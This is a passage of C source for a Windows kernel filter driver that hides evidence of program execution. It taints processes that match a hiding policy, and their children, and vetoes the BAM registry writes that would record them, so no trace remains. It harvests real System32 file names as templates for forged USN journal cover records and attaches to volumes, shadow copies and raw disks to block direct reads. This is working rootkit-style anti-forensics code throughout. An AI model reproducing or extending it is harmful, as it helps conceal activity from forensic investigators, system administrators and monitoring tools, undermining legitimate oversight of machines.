    if (usn_prefix_match_folded((const usn_u16*)p, (usn_u32)chars, k_device, 7u)) {
        if (chars > USN_PATH_MAX) return 0;
        for (ULONG i = 0; i < chars; ++i) out[i] = (WCHAR)usn_fold_unit((usn_u16)p[i]);
        return chars;
    }
    return 0;
}

static void usn_query_parent_pid(HANDLE pid, HANDLE* ppid_out) {
    *ppid_out = NULL;
    HANDLE h = NULL;
    OBJECT_ATTRIBUTES oa;
    InitializeObjectAttributes(&oa, NULL, OBJ_KERNEL_HANDLE, NULL, NULL);
    CLIENT_ID cid;
    cid.UniqueProcess = pid;
    cid.UniqueThread = NULL;
    if (!NT_SUCCESS(ZwOpenProcess(&h, PROCESS_QUERY_LIMITED_INFORMATION, &oa, &cid)) || h == NULL) return;
    PROCESS_BASIC_INFORMATION pbi;
    ULONG ret = 0;
    if (NT_SUCCESS(ZwQueryInformationProcess(h, ProcessBasicInformation, &pbi, sizeof(pbi), &ret))) {
        *ppid_out = (HANDLE)pbi.InheritedFromUniqueProcessId;
    }
    ZwClose(h);
}

// Reads the mapped image's PE header to decide whether it is an executable image (not a DLL).
// Extension-independent, so renamed copies (.tmp, .scr, no extension) still taint their process.
// Runs at PASSIVE_LEVEL; a malformed or concurrently unmapped header fails closed via SEH.
static int usn_pe_is_exe_safe(PVOID image_base) {
    int is_exe = 0;
    if (image_base == NULL) return 0;
    __try {
        const usn_u8* p = (const usn_u8*)image_base;
        if (p[0] == 'M' && p[1] == 'Z') {
            usn_u32 lfanew = usn_rd32(p + 0x3Cu);
            if (lfanew >= 0x40u && lfanew < 0x1000u) {
                const usn_u8* nt = p + lfanew;
                if (nt[0] == 'P' && nt[1] == 'E' && nt[2] == 0 && nt[3] == 0) {
                    // IMAGE_NT_HEADERS.FileHeader.Characteristics at e_lfanew + 4 + 18.
                    usn_u16 chars = usn_rd16(nt + 22u);
                    if ((chars & 0x0002u) != 0u && (chars & 0x2000u) == 0u) is_exe = 1;
                }
            }
        }
    } __except (EXCEPTION_EXECUTE_HANDLER) {
        is_exe = 0;
    }
    return is_exe;
}

// Legacy process notify: on exit (Create == FALSE), erase the PID from the taint set so dead PIDs
// do not occupy slots or match a later process that reuses the same PID.
static VOID UsnProcessNotify(HANDLE ParentId, HANDLE ProcessId, BOOLEAN Create) {
    UNREFERENCED_PARAMETER(ParentId);
    if (Create || ProcessId == NULL) return;
    KIRQL irql;
    KeAcquireSpinLock(&g_state.Lock, &irql);
    tainted_pid_erase(&g_state, ProcessId);
    KeReleaseSpinLock(&g_state.Lock, irql);
}

// Load-image notify: fires at PASSIVE_LEVEL in the context of the image load. For every user-mode
// executable image (PE header check on ImageBase, not the file extension) whose path matches the
// policy or whose parent is already protected, taint the PID and add its exact device path to the
// BAM veto table. BAM writes its UserSettings value at process exit, after this callback, so copies
// and child processes launched from any directory are vetoed. Runs regardless of FilterEnabled.
static VOID UsnLoadImageNotify(PUNICODE_STRING FullImageName, HANDLE ProcessId, PIMAGE_INFO ImageInfo) {
    if (FullImageName == NULL || FullImageName->Buffer == NULL) return;
    if (ImageInfo != NULL && ImageInfo->SystemModeImage) return;
    if (ProcessId == NULL || (ULONG_PTR)ProcessId == 4u) return;
    if (KeGetCurrentIrql() != PASSIVE_LEVEL) return;
    ULONG in_chars = (ULONG)(FullImageName->Length / sizeof(WCHAR));
    if (in_chars < 5u) return;
    if (!usn_pe_is_exe_safe(ImageInfo != NULL ? ImageInfo->ImageBase : NULL)) return;
    if (tainted_pid_contains(&g_state, ProcessId)) return; // already protected: nothing to add

    WCHAR folded[USN_PATH_MAX + 1u];
    ULONG n = usn_normalize_image_path(FullImageName, folded);
    if (n < 6u) return;
    ULONG base_off = 0;
    for (ULONG i = 0; i < n; ++i) {
        if (folded[i] == L'\\') base_off = i + 1;
    }
    if (base_off == 0 || base_off >= n) return;
    usn_u16 base_len = (usn_u16)((n - base_off) * 2u);
    u64 hash = usn_hash_name((const usn_u16*)(folded + base_off), base_len);

    HANDLE ppid = NULL;
    usn_query_parent_pid(ProcessId, &ppid);

    KIRQL irql;
    KeAcquireSpinLock(&g_state.Lock, &irql);
    if (!tainted_pid_contains(&g_state, ProcessId)) {
        int protect = 0;
        if (g_state.PathUsed != 0 && path_rule_match(&g_state, folded, n)) protect = 1;
        else if (g_state.AutoPathUsed != 0 && auto_path_match(&g_state, folded, n)) protect = 1;
        else if ((g_state.NameTableUsed != 0 || g_state.SubstrUsed != 0) &&
                 bam_name_rules_locked(&g_state, (const usn_u16*)(folded + base_off), base_len, hash))
            protect = 1;
        else if (ppid != NULL && tainted_pid_contains(&g_state, ppid)) protect = 1;
        if (protect) {
            tainted_pid_insert(&g_state, ProcessId);
            auto_path_insert(&g_state, folded, n);
        }
    }
    KeReleaseSpinLock(&g_state.Lock, irql);
}
#endif

// Registry callback: veto BAM UserSettings value writes for protected basenames. The write never
// lands in the hive, so there is no BAM value to list and no deleted cell to recover later.
static NTSTATUS usn_registry_callback(PVOID CallbackContext, PVOID Argument1, PVOID Argument2) {
    UNREFERENCED_PARAMETER(CallbackContext);
    if ((ULONG_PTR)Argument1 != (ULONG_PTR)RegNtPreSetValueKey) return STATUS_SUCCESS;
    // No FilterEnabled gate: the BAM registry guard stays active even while USN scrubbing is toggled.
    PREG_SET_VALUE_KEY_INFORMATION info = (PREG_SET_VALUE_KEY_INFORMATION)Argument2;
    if (info == NULL || info->Object == NULL || info->ValueName == NULL) return STATUS_SUCCESS;
    PCUNICODE_STRING key_name = NULL;
    NTSTATUS st = CmCallbackGetKeyObjectIDEx(&g_bam_cookie, info->Object, NULL, &key_name, 0);
    if (!NT_SUCCESS(st) || key_name == NULL || key_name->Buffer == NULL) {
        if (key_name != NULL) CmCallbackReleaseKeyObjectIDEx(key_name);
        return STATUS_SUCCESS;
    }
    int is_bam = usn_wide_contains_upper_ci(key_name->Buffer,
        (ULONG)(key_name->Length / sizeof(WCHAR)), g_bam_key_marker);
    CmCallbackReleaseKeyObjectIDEx(key_name);
    if (!is_bam) return STATUS_SUCCESS;
    if (!usn_bam_value_matches(info->ValueName)) return STATUS_SUCCESS;
    InterlockedIncrement64(&g_state.BamWritesBlocked);
    return STATUS_ACCESS_DENIED;
}

// Reads the live BAM store (\Registry\Machine\System\CurrentControlSet\Services\bam\State\
// UserSettings\<SID>\<device path>) and reports every value whose name matches the current policy
// (path prefixes, lineage auto-paths, name hashes, substring rules). Read-only: nothing is
// modified or deleted. Fills usn_residue_report into the buffered output buffer.
static NTSTATUS usn_scan_bam_report(PVOID buffer, ULONG out_len, ULONG_PTR* info) {
    if (buffer == NULL || out_len < sizeof(usn_residue_report)) return STATUS_BUFFER_TOO_SMALL;
    if (KeGetCurrentIrql() != PASSIVE_LEVEL) return STATUS_INVALID_LEVEL;
    usn_residue_report rep;
    memset(&rep, 0, sizeof(rep));
    static const WCHAR k_bam_root[] =
        L"\\Registry\\Machine\\System\\CurrentControlSet\\Services\\bam\\State\\UserSettings";
    UNICODE_STRING root_name;
    RtlInitUnicodeString(&root_name, k_bam_root);
    OBJECT_ATTRIBUTES oa;
    InitializeObjectAttributes(&oa, &root_name, OBJ_CASE_INSENSITIVE | OBJ_KERNEL_HANDLE, NULL, NULL);
    HANDLE root = NULL;
    NTSTATUS st = ZwOpenKey(&root, KEY_READ, &oa);
    if (!NT_SUCCESS(st) || root == NULL) {
        if (root != NULL) ZwClose(root);
        usn_u8* zeros = (usn_u8*)buffer;
        for (ULONG i = 0; i < (ULONG)sizeof(usn_residue_report); ++i) zeros[i] = 0;
        *info = (ULONG_PTR)sizeof(usn_residue_report);
        return STATUS_SUCCESS; // no BAM store yet: zero residue
    }

    const ULONG scratch_size = 0x10000u;
    UCHAR* scratch = (UCHAR*)ExAllocatePool2(POOL_FLAG_PAGED, scratch_size, (ULONG)USN_POOL_TAG);
    if (scratch == NULL) {
        ZwClose(root);
        return STATUS_INSUFFICIENT_RESOURCES;
    }
    for (ULONG sid_index = 0;; ++sid_index) {
        ULONG got = 0;
        st = ZwEnumerateKey(root, sid_index, KeyBasicInformation, scratch, scratch_size, &got);
        if (st == STATUS_NO_MORE_ENTRIES) break;
        if (!NT_SUCCESS(st)) {
            if (st == STATUS_BUFFER_OVERFLOW || st == STATUS_BUFFER_TOO_SMALL) continue;
            break;
        }
        KEY_BASIC_INFORMATION* kb = (KEY_BASIC_INFORMATION*)scratch;
        if (kb->NameLength == 0 || (kb->NameLength & 1u) != 0 || kb->NameLength > 0xFFFEu) continue;
        UNICODE_STRING sid_name;
        sid_name.Buffer = kb->Name;
        sid_name.Length = (USHORT)kb->NameLength;
        sid_name.MaximumLength = (USHORT)kb->NameLength;
        OBJECT_ATTRIBUTES soa;
        InitializeObjectAttributes(&soa, &sid_name, OBJ_CASE_INSENSITIVE | OBJ_KERNEL_HANDLE, root, NULL);
        HANDLE sid_key = NULL;
        st = ZwOpenKey(&sid_key, KEY_READ, &soa);
        if (!NT_SUCCESS(st) || sid_key == NULL) continue;
        for (ULONG v_index = 0;; ++v_index) {
            ULONG vgot = 0;
            st = ZwEnumerateValueKey(sid_key, v_index, KeyValueBasicInformation, scratch,
                                     scratch_size, &vgot);
            if (st == STATUS_NO_MORE_ENTRIES) break;
            if (!NT_SUCCESS(st)) {
                if (st == STATUS_BUFFER_OVERFLOW || st == STATUS_BUFFER_TOO_SMALL) continue;
                break;
            }
            KEY_VALUE_BASIC_INFORMATION* vb = (KEY_VALUE_BASIC_INFORMATION*)scratch;
            rep.total_values++;
            if (vb->NameLength == 0 || (vb->NameLength & 1u) != 0 || vb->NameLength > 0xFFFEu) continue;
            UNICODE_STRING vname;
            vname.Buffer = vb->Name;
            vname.Length = (USHORT)vb->NameLength;
            vname.MaximumLength = (USHORT)vb->NameLength;
            if (usn_bam_value_matches(&vname)) {
                rep.matched_values++;
                if (rep.returned < USN_RESIDUE_MAX) {
                    ULONG chars = vname.Length / sizeof(WCHAR);
                    if (chars > USN_RESIDUE_PATH_MAX) chars = USN_RESIDUE_PATH_MAX;
                    for (ULONG i = 0; i < chars; ++i)
                        rep.paths[rep.returned][i] = (usn_u16)vname.Buffer[i];
                    rep.paths[rep.returned][chars] = 0;
                    rep.returned++;
                }
            }
        }
        ZwClose(sid_key);
    }
    ExFreePoolWithTag(scratch, (ULONG)USN_POOL_TAG);
    ZwClose(root);

    const usn_u8* src = (const usn_u8*)&rep;
    usn_u8* dst = (usn_u8*)buffer;
    for (ULONG i = 0; i < (ULONG)sizeof(usn_residue_report); ++i) dst[i] = src[i];
    *info = (ULONG_PTR)sizeof(usn_residue_report);
    return STATUS_SUCCESS;
}
#endif

static void usn_fill_stats(usn_stats* out) {
    KIRQL irql;
    KeAcquireSpinLock(&g_state.Lock, &irql);
    out->buffers_scanned = g_state.BuffersScanned;
    out->records_seen = g_state.RecordsSeen;
    out->records_dropped = g_state.RecordsDropped;
    out->frns_registered = g_state.FrnsRegistered;
    out->frns_learned = g_state.FrnsLearned;
    out->names_registered = g_state.NamesRegistered;
    out->raw_journal_blocked = (usn_u64)InterlockedCompareExchange64(&g_state.RawJournalBlocked, 0, 0);
    out->table_rejected = g_state.TableRejected;
    out->substr_registered = g_state.SubstrRegistered;
    out->raw_disk_blocked = (usn_u64)InterlockedCompareExchange64(&g_state.RawDiskBlocked, 0, 0);
    out->raw_volume_blocked = (usn_u64)InterlockedCompareExchange64(&g_state.RawVolumeBlocked, 0, 0);
    out->volume_admin_blocked = (usn_u64)InterlockedCompareExchange64(&g_state.VolumeAdminBlocked, 0, 0);
    out->handles_closed = (usn_u64)InterlockedCompareExchange64(&g_state.HandlesClosed, 0, 0);
    out->handle_sweeps = (usn_u64)InterlockedCompareExchange64(&g_state.HandleSweeps, 0, 0);
    out->cursor_remaps = (usn_u64)InterlockedCompareExchange64(&g_state.CursorRemaps, 0, 0);
    out->records_renumbered = (usn_u64)InterlockedCompareExchange64(&g_state.RecordsRenumbered, 0, 0);
    out->cover_bytes_written = (usn_u64)InterlockedCompareExchange64(&g_state.CoverBytesWritten, 0, 0);
    out->policy_hidden = (usn_u64)InterlockedCompareExchange64(&g_state.PolicyHidden, 0, 0);
    out->records_skipped = (usn_u64)InterlockedCompareExchange64(&g_state.RecordsSkipped, 0, 0);
    out->unpriv_reads_filtered = (usn_u64)InterlockedCompareExchange64(&g_state.UnprivReadsFiltered, 0, 0);
    out->file_usn_reads_filtered = (usn_u64)InterlockedCompareExchange64(&g_state.FileUsnReadsFiltered, 0, 0);
    out->mft_records_blocked = (usn_u64)InterlockedCompareExchange64(&g_state.MftRecordsBlocked, 0, 0);
    out->bam_writes_blocked = (usn_u64)InterlockedCompareExchange64(&g_state.BamWritesBlocked, 0, 0);
    out->frn_table_used = (usn_u32)g_state.FrnTableUsed;
    out->name_table_used = (usn_u32)g_state.NameTableUsed;
    out->filter_enabled = (usn_u32)g_state.FilterEnabled;
    out->device_finalized = (usn_u32)g_state.Finalized;
    out->volumes_attached = (usn_u32)g_state.VolumesAttached;
    out->disks_attached = (usn_u32)g_state.DisksAttached;
    out->unload_armed = (usn_u32)g_state.UnloadArmed;
    out->pnp_events = (usn_u32)g_state.PnpEvents;
    out->substr_used = (usn_u32)g_state.SubstrUsed;
    out->policy_flags = (usn_u32)g_state.PolicyFlags;
    out->cover_templates = (usn_u32)InterlockedCompareExchange(&g_cover_template_count, 0, 0);
    out->path_rules_used = (usn_u32)g_state.PathUsed;
#if USN_BAM_LINEAGE
    out->bam_auto_paths_registered = g_state.AutoPathsRegistered;
    out->auto_paths_used = (usn_u32)g_state.AutoPathUsed;
    {
        usn_u32 tainted = 0;
        for (ULONG i = 0; i < USN_PID_SLOTS; ++i) {
            if (g_state.TaintedPids[i] != 0) tainted++;
        }
        out->lineaged_pids = tainted;
    }
#else
    out->bam_auto_paths_registered = 0;
    out->auto_paths_used = 0;
    out->lineaged_pids = 0;
#endif
    KeReleaseSpinLock(&g_state.Lock, irql);
}

static ULONG usn_copy_out_stats(PVOID out_buf, ULONG out_len) {
    if (!out_buf || out_len < sizeof(usn_stats)) return 0;
    usn_stats s;
    usn_fill_stats(&s);
    const usn_u8* src = (const usn_u8*)&s;
    usn_u8* dst = (usn_u8*)out_buf;
    for (ULONG i = 0; i < (ULONG)sizeof(usn_stats); ++i) dst[i] = src[i];
    return (ULONG)sizeof(usn_stats);
}

// Cover-record templates harvested once at PASSIVE_LEVEL from real benign System32 files. The
// names cover the common 6..24 character range; each template stores the opened file's real FRN,
// the System32 directory FRN as parent, and the ASCII basename. Nonpaged and immutable after the
// count is published, so the FSCTL completion path reads them at <= DISPATCH_LEVEL safely.
static const char* const g_template_candidates[] = {
    "at.exe", "bi.dll", "ci.dll", "es.dll", "fc.exe", "kd.dll", "mf.dll", "mi.dll", "sc.exe",
    "usk.rs", "WEB.rs", "WF.msc", "alg.exe", "ARP.EXE", "atl.dll", "bcd.dll", "BFE.DLL",
    "cca.dll", "cdd.dll", "cdp.dll", "cero.rs", "cic.dll", "cmd.exe", "csrr.rs", "dab.dll",
    "das.dll", "dps.dll", "dpx.dll", "drt.dll", "dwm.exe", "DXP.dll", "els.dll", "esrb.rs",
    "evr.dll", "fde.dll", "fms.dll", "ftp.exe", "hal.dll", "hid.dll", "hvc.exe", "ias.dll",
    "icu.dll", "iri.dll", "ISM.dll", "ISM.exe", "joy.cpl", "lpk.dll", "lsm.dll", "MCU.exe",
    "mmc.exe", "mpr.dll", "MRT.exe", "msg.exe", "msi.dll", "MSNP.ax", "MTF.dll", "nci.dll",
    "net.exe", "nsi.dll", "osk.exe", "P2P.dll", "pcbp.rs", "pcl.sep", "pdh.dll", "pegi.rs",
    "pid.dll", "pla.dll", "psr.exe", "qdv.dll", "reg.exe", "rtm.dll", "sas.dll", "sbe.dll",
    "sfc.dll", "sfc.exe", "slc.dll", "spp.dll", "SRH.dll", "srm.dll", "sti.dll", "sud.dll",
    "svf.dll", "sxs.dll", "tar.exe", "tbs.dll", "tdc.ocx", "tdh.dll", "tpm.msc", "umb.dll",
    "url.dll", "vac.dll", "VAN.dll", "vds.exe", "vid.dll", "wci.dll", "wdc.dll", "wdi.dll",
    "wer.dll", "wmi.dll", "wmp.dll", "Wpc.dll", "wpr.exe", "wpx.dll", "wsl.exe", "wvc.dll",
    "amsi.dll", "apds.dll", "avrt.dll", "boot.sdi", "calc.exe", "chcp.com", "clip.exe",
    "comp.exe", "curl.exe", "d2d1.dll", "d3d9.dll", "DAMM.dll", "dccw.exe", "DDDS.dll",
    "desk.cpl", "Dism.exe", "djctq.rs", "Dsui.dll", "dtsh.dll", "dxgi.dll", "fcon.dll",
    "find.exe", "fphc.dll", "help.exe", "hmkd.dll", "html.iec", "htui.dll", "icmp.dll",
    "ieui.dll", "IHDS.dll", "intl.cpl", "itss.dll", "laps.dll", "lz32.dll", "main.cpl",
    "mfds.dll", "mfps.dll", "mode.com", "more.com", "msdt.exe", "msra.exe", "ncpa.cpl",
    "ncsi.dll", "net1.exe", "neth.dll", "NPSM.dll", "nvml.dll", "onex.dll", "p9np.dll",
    "PING.EXE", "pots.dll", "qasf.dll", "qcap.dll", "qdvd.dll", "qmgr.dll", "rsop.msc",
    "rtpm.dll", "SDDS.dll", "Sens.dll", "setx.exe", "skci.dll", "slui.exe", "smss.exe",
    "sort.exe", "sppc.dll", "srms.dat", "ssdm.dll", "tree.com", "trie.dll", "tsmf.dll",
    "ubpm.dll", "uDWM.dll", "ufat.dll", "ulib.dll", "umpo.dll", "upfc.exe", "upnp.dll",
    "ureg.dll", "uudf.dll", "vmms.exe", "vmsp.exe", "vmwp.exe", "WfHC.dll", "wisp.dll",
    "wldp.dll", "wosc.dll", "wslg.exe", "wups.dll", "wusa.exe", "advapi32.dll", "kernel32.dll",
    "ntdll.dll", "user32.dll", "shell32.dll", "gdi32.dll", "ole32.dll", "msvcrt.dll",
    "sechost.dll", "rpcrt4.dll", "combase.dll", "bcrypt.dll", "winhttp.dll", "wininet.dll",
    "crypt32.dll", "msctf.dll", "iertutil.dll", "windows.storage.dll", "twinapi.appcore.dll",
    "Windows.UI.Xaml.dll", "Windows.UI.Core.dll", "profapi.dll", "wintrust.dll",
    "oleaut32.dll", "imm32.dll", "version.dll", "uxtheme.dll", "dwrite.dll", "d3d11.dll",
    "setupapi.dll", "cfgmgr32.dll", "devobj.dll", "drvstore.dll", "esent.dll", "fveapi.dll",
    "gpapi.dll", "ktmw32.dll", "mswsock.dll", "ncrypt.dll", "netapi32.dll", "ntasn1.dll",
    "psapi.dll", "samcli.dll", "samsrv.dll", "schedcli.dll", "secur32.dll", "sspicli.dll",
    "userenv.dll", "usp10.dll", "wevtapi.dll", "wkscli.dll", "ws2_32.dll", "wtsapi32.dll",
    "xmllite.dll", "ncobjapi.dll", "npmproxy.dll", "nlaapi.dll", "dnsapi.dll", "dhcpcsvc.dll",
    "FWPUCLNT.DLL", "winmm.dll", "winsta.dll", "msimg32.dll", "msacm32.dll", "avicap32.dll",
    "comctl32.dll", "msscript.ocx", "shlwapi.dll", "propsys.dll"
};

static int usn_query_file_index(const WCHAR* path, int directory, u64* index_out) {
    UNICODE_STRING name;
    RtlInitUnicodeString(&name, path);
    OBJECT_ATTRIBUTES oa;
    InitializeObjectAttributes(&oa, &name, OBJ_CASE_INSENSITIVE | OBJ_KERNEL_HANDLE, NULL, NULL);
    IO_STATUS_BLOCK iosb;
    HANDLE handle = NULL;
    NTSTATUS status = ZwOpenFile(&handle, FILE_READ_ATTRIBUTES | SYNCHRONIZE, &oa, &iosb,
                                 FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
                                 FILE_SYNCHRONOUS_IO_NONALERT |
                                     (directory ? FILE_DIRECTORY_FILE : FILE_NON_DIRECTORY_FILE));
    if (!NT_SUCCESS(status) || handle == NULL) return 0;
    FILE_INTERNAL_INFORMATION info;
    memset(&info, 0, sizeof(info));
    status = ZwQueryInformationFile(handle, &iosb, &info, sizeof(info), FileInternalInformation);
    ZwClose(handle);
    if (!NT_SUCCESS(status)) return 0;
    u64 index = (u64)info.IndexNumber.QuadPart;
    if (index == 0) return 0;
    *index_out = index;
    return 1;
}

// Caller holds g_volume_mutex at PASSIVE_LEVEL (rescan path). Populates the nonpaged template
// bank once; failures leave the bank empty and the core cover generator uses its fallback.
static void usn_harvest_cover_templates(void) {
#if USN_HARVEST_TEMPLATES
    if (g_cover_templates == NULL) return;
    if (InterlockedCompareExchange(&g_cover_template_count, 0, 0) != 0) return;
    if (KeGetCurrentIrql() != PASSIVE_LEVEL) return;
    static const WCHAR k_sys32[] = L"\\SystemRoot\\System32";
    u64 parent = 0;
    if (!usn_query_file_index(k_sys32, 1, &parent)) return;

    LONG count = 0;
    const LONG candidate_count = (LONG)(sizeof(g_template_candidates) / sizeof(g_template_candidates[0]));
    for (LONG i = 0; i < candidate_count && count < (LONG)USN_COVER_MAX_TEMPLATES; ++i) {
        const char* base = g_template_candidates[i];
        ULONG name_chars = 0;
        while (base[name_chars] != '\0') ++name_chars;
        if (name_chars == 0 || name_chars > USN_COVER_NAME_CHARS) continue;

        WCHAR path[160];
        ULONG plen = 0;
        while (k_sys32[plen] != L'\0') { path[plen] = k_sys32[plen]; ++plen; }
        path[plen++] = L'\\';
        for (ULONG k = 0; k < name_chars; ++k) path[plen++] = (WCHAR)(unsigned char)base[k];
        path[plen] = L'\0';

        u64 frn = 0;
        if (!usn_query_file_index(path, 0, &frn)) continue;
        usn_cover_template* t = &g_cover_templates[count];
        t->frn = frn;
        t->parent_frn = parent;
        t->attributes = 0x20u; // FILE_ATTRIBUTE_ARCHIVE (typical System32 file)
        t->name_chars = (usn_u16)name_chars;
        for (ULONG k = 0; k < name_chars; ++k) t->name[k] = (usn_u16)(unsigned char)base[k];
        count++;
    }
    if (count > 0) InterlockedExchange(&g_cover_template_count, count);
#else
    UNREFERENCED_PARAMETER(g_cover_templates);
#endif
}

// ---------------------------------------------------------------------------------------------
// Volume attach / detach

static void usn_build_volume_name(UNICODE_STRING* name, WCHAR* buf, const WCHAR* prefix, ULONG number) {
    ULONG len = 0;
    while (prefix[len] != L'\0') { buf[len] = prefix[len]; ++len; }
    WCHAR digits[12];
    ULONG d = 0;
    if (number == 0) digits[d++] = L'0';
    while (number > 0) { digits[d++] = (WCHAR)(L'0' + (number % 10u)); number /= 10u; }
    while (d > 0) buf[len++] = digits[--d];
    buf[len] = L'\0';
    name->Buffer = buf;
    name->Length = (USHORT)(len * sizeof(WCHAR));
    name->MaximumLength = (USHORT)((len + 1u) * sizeof(WCHAR));
}

static int usn_target_already_filtered(PDEVICE_OBJECT target) {
    for (ULONG i = 0; i < g_filter_count; ++i) {
        if (g_filter_devices[i] == target) return 1;
        PUSN_FILTER_EXT existing = (PUSN_FILTER_EXT)g_filter_devices[i]->DeviceExtension;
        if (existing != NULL && existing->TargetDevice == target) return 1;
    }
    return 0;
}

// Caller holds g_volume_mutex. Only attaches above a mounted file system volume device:
// attaching below a raw volume or snapshot device would leave the file system that mounts later on
// top of us, outside the filter path. A skipped device is retried on the next rescan.
static void usn_try_attach(PDRIVER_OBJECT drv, const WCHAR* prefix, ULONG number) {
    WCHAR name_buf[64];
    UNICODE_STRING name;
    usn_build_volume_name(&name, name_buf, prefix, number);

    PFILE_OBJECT file_obj = NULL;
    PDEVICE_OBJECT target = NULL;
    NTSTATUS status = IoGetDeviceObjectPointer(&name, FILE_READ_ATTRIBUTES, &file_obj, &target);
    if (!NT_SUCCESS(status) || target == NULL || file_obj == NULL) {
        if (file_obj != NULL) ObDereferenceObject(file_obj);
        return;
    }

    // NTFS volume devices (and already-attached FS filter devices that copy this type) are
    // FILE_DEVICE_DISK_FILE_SYSTEM. Our own filter device is FILE_DEVICE_UNKNOWN, so an already
    // filtered volume exits here before the dedupe loop.
    if (target->DeviceType != FILE_DEVICE_DISK_FILE_SYSTEM) {
        ObDereferenceObject(file_obj);
        return;
    }
    if (usn_target_already_filtered(target) || g_filter_count >= USN_MAX_FILTER_DEVICES) {
        ObDereferenceObject(file_obj);
        return;
    }

    PDEVICE_OBJECT filter_dev = NULL;
    status = IoCreateDevice(drv, sizeof(USN_FILTER_EXT), NULL, FILE_DEVICE_UNKNOWN, 0, FALSE, &filter_dev);
    if (!NT_SUCCESS(status) || filter_dev == NULL) {
        ObDereferenceObject(file_obj);
        return;
    }

    filter_dev->Flags |= (target->Flags & (DO_BUFFERED_IO | DO_DIRECT_IO | DO_POWER_PAGABLE));
    PDEVICE_OBJECT lower = IoAttachDeviceToDeviceStack(filter_dev, target);
    if (lower == NULL) {
        IoDeleteDevice(filter_dev);
        ObDereferenceObject(file_obj);
        return;
    }
    filter_dev->Flags &= ~DO_DEVICE_INITIALIZING;

    PUSN_FILTER_EXT ext = (PUSN_FILTER_EXT)filter_dev->DeviceExtension;
    ext->Magic = USN_FILTER_MAGIC;
    ext->Kind = USN_FILTER_KIND_VOLUME;
    ext->LowerDevice = lower;
    ext->TargetDevice = target;
    g_filter_devices[g_filter_count++] = filter_dev;
    InterlockedIncrement(&g_state.VolumesAttached);
    ObDereferenceObject(file_obj);
}

#if USN_LOCK_RAW_DISK
// Caller holds g_volume_mutex. Attach above the disk device stack for \Device\HarddiskN\DR0.
// Only user-mode IRP_MJ_CREATE is denied there, which blocks \\.\PhysicalDriveN raw opens while
// kernel-mode storage/volume traffic (including user file reads issued through NTFS) passes.
static void usn_try_attach_disk(PDRIVER_OBJECT drv, ULONG number) {
    static const WCHAR k_prefix[] = L"\\Device\\Harddisk";
    static const WCHAR k_suffix[] = L"\\DR0";
    WCHAR name_buf[64];
    ULONG len = 0;
    while (k_prefix[len] != L'\0') { name_buf[len] = k_prefix[len]; ++len; }
    WCHAR digits[12];
    ULONG d = 0;
    if (number == 0) digits[d++] = L'0';
    while (number > 0) { digits[d++] = (WCHAR)(L'0' + (number % 10u)); number /= 10u; }
    while (d > 0) name_buf[len++] = digits[--d];
    for (ULONG i = 0; i < (ULONG)(sizeof(k_suffix) / sizeof(k_suffix[0])); ++i) name_buf[len++] = k_suffix[i];
    UNICODE_STRING name;
    name.Buffer = name_buf;
    name.Length = (USHORT)((len - 1u) * sizeof(WCHAR));
    name.MaximumLength = (USHORT)(len * sizeof(WCHAR));

    PFILE_OBJECT file_obj = NULL;
    PDEVICE_OBJECT target = NULL;
    NTSTATUS status = IoGetDeviceObjectPointer(&name, FILE_READ_ATTRIBUTES, &file_obj, &target);
    if (!NT_SUCCESS(status) || target == NULL || file_obj == NULL) {
        if (file_obj != NULL) ObDereferenceObject(file_obj);
        return;
    }
    if (target->DeviceType != FILE_DEVICE_DISK) {
        ObDereferenceObject(file_obj);
        return;
    }
    if (usn_target_already_filtered(target) || g_filter_count >= USN_MAX_FILTER_DEVICES) {
        ObDereferenceObject(file_obj);
        return;
    }

    PDEVICE_OBJECT filter_dev = NULL;
    status = IoCreateDevice(drv, sizeof(USN_FILTER_EXT), NULL, FILE_DEVICE_UNKNOWN, 0, FALSE, &filter_dev);
    if (!NT_SUCCESS(status) || filter_dev == NULL) {
        ObDereferenceObject(file_obj);
        return;
    }
    filter_dev->Flags |= (target->Flags & (DO_BUFFERED_IO | DO_DIRECT_IO | DO_POWER_PAGABLE));
    PDEVICE_OBJECT lower = IoAttachDeviceToDeviceStack(filter_dev, target);
    if (lower == NULL) {
        IoDeleteDevice(filter_dev);
        ObDereferenceObject(file_obj);
        return;
    }
    filter_dev->Flags &= ~DO_DEVICE_INITIALIZING;
    PUSN_FILTER_EXT ext = (PUSN_FILTER_EXT)filter_dev->DeviceExtension;
    ext->Magic = USN_FILTER_MAGIC;
    ext->Kind = USN_FILTER_KIND_RAW_DISK;
    ext->LowerDevice = lower;
    ext->TargetDevice = target;
    g_filter_devices[g_filter_count++] = filter_dev;
    InterlockedIncrement(&g_state.DisksAttached);
    ObDereferenceObject(file_obj);
}
#endif

static ULONG usn_rescan_volumes(PDRIVER_OBJECT drv) {
    static const WCHAR k_volume_prefix[] = L"\\Device\\HarddiskVolume";
#if USN_ATTACH_SHADOW
    static const WCHAR k_shadow_prefix[] = L"\\Device\\HarddiskVolumeShadowCopy";
#endif
    KeWaitForSingleObject(&g_volume_mutex, Executive, KernelMode, FALSE, NULL);
    usn_harvest_cover_templates();
    ULONG before = g_filter_count;
    for (ULONG n = 1; n <= USN_VOLUME_SCAN_MAX; ++n) usn_try_attach(drv, k_volume_prefix, n);
#if USN_ATTACH_SHADOW
    for (ULONG n = 1; n <= USN_SHADOW_SCAN_MAX; ++n) usn_try_attach(drv, k_shadow_prefix, n);
#endif
#if USN_LOCK_RAW_DISK
    for (ULONG n = 0; n < USN_DISK_SCAN_MAX; ++n) usn_try_attach_disk(drv, n);
#endif
    ULONG count = g_filter_count;
    KeReleaseMutex(&g_volume_mutex, FALSE);
    // New filter devices widen which handles are raw targets; sweep synchronously here (always
    // PASSIVE on the rescan/PnP/refresh paths) so the sweep window is not deferred to a work item.
    if (count > before && !usn_sweep_raw_handles()) {
        InterlockedExchange(&g_sweep_pending, 1);
    }
    return (ULONG)InterlockedCompareExchange(&g_state.VolumesAttached, 0, 0);
}

#if USN_PNP_NOTIFY
// Volume device-interface arrival: NTFS just mounted (or a VSS snapshot was exposed). Rescan
// immediately instead of waiting for the timer tick; g_volume_mutex serializes with the timer.
static NTSTATUS UsnPnpNotify(PVOID NotificationStructure, PVOID Context) {
    UNREFERENCED_PARAMETER(NotificationStructure);
    UNREFERENCED_PARAMETER(Context);
    if (g_unloading != 0 || g_driver_object == NULL) return STATUS_SUCCESS;
    InterlockedIncrement(&g_state.PnpEvents);
    usn_rescan_volumes(g_driver_object);
    return STATUS_SUCCESS;
}
#endif

// Retries pending post-exit deletes (USN_IOCTL_QUEUE_DELETE) at PASSIVE_LEVEL. Each slot holds an
